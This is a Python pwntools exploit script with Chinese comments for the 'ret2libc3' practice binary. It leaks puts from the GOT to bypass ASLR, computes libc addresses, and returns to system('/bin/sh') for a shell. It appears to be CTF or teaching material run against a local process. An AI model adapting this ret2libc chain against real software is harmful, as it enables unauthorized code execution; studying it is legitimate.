#!/usr/bin/env python3
"""
ret2libc3 — 通过 PLT/GOT 泄漏 libc 基地址，绕过 ASLR
=====================================================
程序：bamboofox 提供的 ret2libc3（32 位 i386 ELF）

漏洞：main() 中 gets() 栈溢出。

难点（相比前面案例）：
  - 程序中无 system() 调用
  - 程序中无 "/bin/sh" 字符串
  - ASLR 开启 → 每次运行 libc 加载地址不同，system/"/bin/sh" 地址不固定

利用思路：
  1. 第一次溢出：通过 puts(puts@got) 泄漏 puts 在 libc 中的运行时地址
  2. 计算 libc 基地址：libc_base = leaked_puts - puts_offset
  3. 计算 system 地址和 "/bin/sh" 地址
  4. 返回 main()（再次触发溢出）
  5. 第二次溢出：system("/bin/sh")

关键公式：
  A_symbol = B_libc + O_symbol
  其中 O_symbol 是符号在 libc 文件中相对于 libc 基地址的偏移（固定值）

PLT/GOT 机制：
  - puts@plt: PLT 中 puts 的入口，代码，负责调用 puts（首次调用会触发动态解析）
  - puts@got: GOT 中存储 puts 运行时真实地址的位置（动态解析后由链接器填写）
  - 第一次调用 puts 之后，got[puts] 中保存了 puts 的运行时地址
  - 通过 puts(puts@got) 可以打印出这个地址（4 字节），从而泄漏 libc 位置

注意：
  - 本脚本使用的 libc 偏移需要与实际运行环境的 libc 版本匹配
  - 可用 ldd ./ret2libc3 确认 libc 路径，再用 readelf -s libc.so.6 | grep -E " puts | system "
  - 本地测试时可以直接用 elf.libc 自动加载
"""

from pwn import *

BINARY = './binaries/ret2libc3'

def exploit():
    elf = ELF(BINARY)
    # 自动加载对应的 libc（需要在 Linux 环境且已安装 i386 libc）
    libc = elf.libc

    p = process(BINARY)

    # 地址
    puts_plt = elf.plt['puts']
    puts_got = elf.got['puts']
    main_addr = elf.symbols['main']

    offset = 0x6c + 4

    # ========== 第一次溢出：泄漏 puts 运行时地址 ==========
    # 栈布局：
    #   [padding][puts@plt][main_addr][puts@got]
    #    - 调用 puts(puts@got) 打印 got 中 puts 的真实地址
    #    - 返回到 main，触发第二次溢出机会
    payload1 = flat([
        b'A' * offset,
        puts_plt,
        main_addr,   # puts 的返回地址 → 重新进入 main
        puts_got,    # puts 的参数：输出 got[puts]
    ])

    p.recvuntil(b'No surprise for you')
    p.sendline(payload1)

    # 读取 4 字节泄漏的地址（puts 输出后会有换行符）
    leaked = p.recv(4)
    puts_addr = u32(leaked)
    log.success(f"leaked puts @ {hex(puts_addr)}")

    # ========== 计算 libc 基地址 ==========
    libc_base = puts_addr - libc.symbols['puts']
    system_addr = libc_base + libc.symbols['system']
    binsh_addr  = libc_base + next(libc.search(b'/bin/sh\x00'))

    log.info(f"libc base:  {hex(libc_base)}")
    log.info(f"system:     {hex(system_addr)}")
    log.info(f"/bin/sh:    {hex(binsh_addr)}")

    # ========== 第二次溢出：system("/bin/sh") ==========
    payload2 = flat([
        b'A' * offset,
        system_addr,
        0xdeadbeef,
        binsh_addr,
    ])

    p.recvuntil(b'No surprise for you')
    p.sendline(payload2)
    p.interactive()

if __name__ == '__main__':
    exploit()
